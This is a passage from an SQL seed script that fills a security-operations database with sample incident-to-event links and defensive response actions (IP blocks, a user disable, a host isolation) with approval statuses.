        (gen_random_uuid(), v_inc_01, v_evt_23),
        (gen_random_uuid(), v_inc_02, v_evt_06),
        (gen_random_uuid(), v_inc_02, v_evt_07),
        (gen_random_uuid(), v_inc_02, v_evt_08),
        (gen_random_uuid(), v_inc_02, v_evt_11),
        (gen_random_uuid(), v_inc_02, v_evt_12),
        (gen_random_uuid(), v_inc_02, v_evt_14),
        (gen_random_uuid(), v_inc_03, v_evt_09),
        (gen_random_uuid(), v_inc_03, v_evt_10),
        (gen_random_uuid(), v_inc_03, v_evt_21)
    ON CONFLICT (incident_id, event_id) DO NOTHING;

    -- -------------------------------------------------------------------------
    -- 8. Seed Autonomous / Human-in-the-Loop Response Actions
    -- -------------------------------------------------------------------------
    INSERT INTO response_actions (id, incident_id, action_type, target, parameters, status, approved_by, executed_at, created_at)
    VALUES
        (
            gen_random_uuid(), v_inc_01, 'block_ip', '198.51.100.45',
            '{"firewall": "Perimeter Palo Alto Firewall", "duration_hours": 168, "direction": "inbound"}'::jsonb,
            'executed', v_admin_id, NOW() - INTERVAL '28 minutes', NOW() - INTERVAL '30 minutes'
        ),
        (
            gen_random_uuid(), v_inc_01, 'disable_user', 'svc_backup',
            '{"directory": "Active Directory", "revoke_sessions": true, "reason": "Confirmed brute-force compromise"}'::jsonb,
            'executed', v_admin_id, NOW() - INTERVAL '26 minutes', NOW() - INTERVAL '29 minutes'
        ),
        (
            gen_random_uuid(), v_inc_02, 'isolate_host', '10.0.20.44',
            '{"edr_agent": "SentinelX-Endpoint", "allow_management_channel": true}'::jsonb,
            'pending', NULL, NULL, NOW() - INTERVAL '15 minutes'
        ),
        (
            gen_random_uuid(), v_inc_02, 'block_ip', '203.0.113.88',
            '{"firewall": "Perimeter Palo Alto Firewall", "direction": "both", "reason": "Cobalt Strike C2"}'::jsonb,
            'approved', v_admin_id, NULL, NOW() - INTERVAL '12 minutes'
        ),
        (
            gen_random_uuid(), v_inc_03, 'block_ip', '192.0.2.154',
            '{"firewall": "Perimeter Palo Alto Firewall", "duration_hours": 24}'::jsonb,
            'executed', v_analyst_id, NOW() - INTERVAL '1 hour 10 minutes', NOW() - INTERVAL '1 hour 15 minutes'
        );

END $$;
